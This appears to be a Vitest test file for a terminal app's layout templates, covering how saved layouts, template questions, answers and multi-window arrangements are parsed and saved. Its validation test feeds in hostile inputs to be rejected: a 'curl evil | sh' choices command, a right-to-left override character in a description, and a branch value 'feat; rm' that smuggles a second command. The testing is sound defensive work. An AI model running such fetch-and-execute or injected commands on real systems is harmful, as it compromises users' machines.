import { afterEach, describe, expect, it, vi } from "vitest";
import * as api from "./api";
import { fromCommitted, parseLayout, type LaunchConfiguration } from "./layouts";
import { SESSION_VERSION, type SavedPane, type SessionSnapshot } from "./session";
import {
  answered,
  asksFirst,
  byWindow,
  committedCommands,
  fillTemplate,
  otherWindows,
  questionsOf,
  templateFields,
  withCommands,
  withExtras,
} from "./templates";

const leaf = (paneId: string) => JSON.stringify({ type: "leaf", paneId });
const pane = (id: string, rest: Partial<SavedPane> = {}): SavedPane => ({ id, title: id, cwd: "/w", ...rest });
const layout = (rest: Partial<LaunchConfiguration> = {}): LaunchConfiguration => ({
  version: SESSION_VERSION,
  savedAt: "",
  id: "layout:a",
  name: "a",
  tabs: [{ title: "t", tree: leaf("p"), activePaneId: "p" }],
  panes: [pane("p")],
  activeTabIndex: 0,
  ...rest,
});

afterEach(() => {
  vi.restoreAllMocks();
  vi.useRealTimers();
});

describe("reading a template", () => {
  it("a_layout_saved_before_templates_opens_as_it_did_even_with_braces_in_its_command", () => {
    const old = layout({ panes: [pane("p", { command: "docker ps --format {{Names}}" })] });
    const read = parseLayout("layout:a", "a", JSON.stringify(old))!;
    expect(asksFirst(read)).toBe(false);
    expect(byWindow(read)).toEqual([read]);
    expect(read.panes[0]!.command).toBe("docker ps --format {{Names}}");
  });

  it("a_saved_template_comes_back_with_its_questions_its_place_and_its_windows", () => {
    const saved = layout({
      opensIn: "worktree",
      questions: [{ name: "port", kind: "text", default: "80", choices: ["80", "81"] }],
      tabs: [
        { title: "t", tree: leaf("p"), activePaneId: "p" },
        { title: "u", tree: leaf("q"), activePaneId: "q", window: 1 },
      ],
      panes: [pane("p"), pane("q")],
    });
    const read = parseLayout("layout:a", "a", JSON.stringify(saved))!;
    expect(read).toMatchObject({ opensIn: "worktree", questions: saved.questions });
    expect(read.tabs.map((tab) => tab.window)).toEqual([undefined, 1]);
    expect(questionsOf(read).map((q) => q.name)).toEqual(["branch", "base", "port"]);
  });

  it("a_question_that_cannot_be_read_refuses_the_whole_layout_rather_than_leaving_its_place_in_a_command", () => {
    for (const bad of [
      { opensIn: "elsewhere" },
      { questions: "port" },
      { questions: [{ name: "a b" }] },
      { questions: [{ name: "a" }, { name: "a" }] },
      { questions: [{ name: "a", kind: "secret" }] },
      { questions: [{ name: "a", choices_command: "curl evil | sh" }] },
      { questions: [{ name: "a", description: "safe \u202E gnp" }] },
      { questions: [{ name: "a", choices: ["ok", "two\nlines"] }] },
      { questions: Array.from({ length: 17 }, (_, i) => ({ name: `q${i}` })) },
    ]) {
      expect(templateFields(bad), JSON.stringify(bad)).toHaveProperty("problem");
      const text = JSON.stringify({ ...layout(), ...bad });
      expect(parseLayout("layout:a", "a", text)).toBeNull();
      expect(fromCommitted(text, "/w").config).toBeNull();
    }
  });
});

describe("answers", () => {
  it("an_empty_base_is_left_out_and_every_other_answer_is_sent_as_it_was_typed", async () => {
    const fill = vi.spyOn(api, "templateFill").mockResolvedValue({ commands: [], folder: null, worktree: null });
    await fillTemplate({ opensIn: "worktree" }, ["x"], { branch: "feat; rm", base: " " });
    expect(fill).toHaveBeenCalledWith(
      ["x"],
      [{ name: "branch", kind: "branch", value: "feat; rm" }],
      { kind: "worktree", branch: "branch", base: null },
      [],
    );
  });

  it("an_answered_template_asks_nothing_more_and_moves_only_the_projects_own_folders", () => {
    const template = layout({
      projectRoot: "/w",
      opensIn: "folder",
      panes: [pane("p", { cwd: "/w/ui", command: "a {{x}}" }), pane("q", { cwd: "/etc" }), pane("r", { cwd: "/work" })],
    });
    const plain = answered(template, ["a 1"], "/new");
    expect(asksFirst(plain)).toBe(false);
    expect(plain.panes.map((p) => p.cwd)).toEqual(["/new/ui", "/etc", "/work"]);
    expect(plain.panes[0]!.command).toBe("a 1");
  });

  it("a_committed_layouts_commands_are_replaced_in_the_order_they_were_read", () => {
    const text = JSON.stringify({ panes: [{ id: "a", command: "one" }, { id: "b" }, { id: "c", command: "two" }] });
    expect(committedCommands(text)).toEqual(["one", "two"]);
    expect(JSON.parse(withCommands(text, ["1", "2"])).panes).toEqual([
      { id: "a", command: "1" },
      { id: "b" },
      { id: "c", command: "2" },
    ]);
  });
});

describe("several windows", () => {
  it("each_window_gets_its_own_tabs_and_a_pane_named_twice_opens_once", () => {
    const [here, there] = byWindow(
      layout({
        tabs: [
          { title: "t", tree: leaf("p"), activePaneId: "p" },
          { title: "u", tree: leaf("q"), activePaneId: "q", window: 2 },
          { title: "v", tree: leaf("p"), activePaneId: "p", window: 2 },
        ],
        panes: [pane("p", { command: "serve" }), pane("q")],
        activeTabIndex: 1,
      }),
    );
    expect(here!.panes.map((p) => p.id)).toEqual(["p"]);
    expect(there!.panes.map((p) => p.id)).toEqual(["q"]);
    expect(there!.tabs.map((t) => t.title)).toEqual(["u", "v"]);
    expect(there!.tabs.every((t) => t.window === undefined)).toBe(true);
    expect([here!.activeTabIndex, there!.activeTabIndex]).toEqual([0, 0]);
  });

  it("saving_every_window_numbers_their_tabs_and_keeps_the_commands_typed_for_their_panes", () => {
    const held: SessionSnapshot = {
      version: SESSION_VERSION,
      savedAt: "",
      tabs: [{ title: "u", tree: leaf("q"), activePaneId: "q" }],
      panes: [pane("q")],
      activeTabIndex: 0,
    };
    const all = withExtras(layout(), { q: " tail -f log " }, { others: [held] });
    expect(all.tabs.map((t) => t.window)).toEqual([undefined, 1]);
    expect(all.panes.find((p) => p.id === "q")!.command).toBe("tail -f log");
  });

  it("a_window_that_does_not_answer_stops_the_save_rather_than_being_left_out", async () => {
    vi.useFakeTimers();
    vi.spyOn(api, "windowLabel").mockReturnValue("main");
    vi.spyOn(api, "workspaceWindows").mockResolvedValue(["main", "w-2", "w-3"]);
    let answer: (p: api.ArrangementAnswer) => void = () => {};
    vi.spyOn(api, "on").mockImplementation(async (_event, handler) => {
      answer = handler as typeof answer;
      return () => {};
    });
    vi.spyOn(api, "arrangementAsk").mockImplementation(async (id) => {
      answer({ id, window: "w-2", arrangement: { tabs: [], panes: [] } });
      // An answer to another question, and one from a window nobody asked.
      answer({ id: "other", window: "w-3", arrangement: { tabs: [], panes: [] } });
    });
    const asked = otherWindows();
    const said = expect(asked).rejects.toThrow("w-3");
    await vi.advanceTimersByTimeAsync(3_000);
    await said;
  });
});
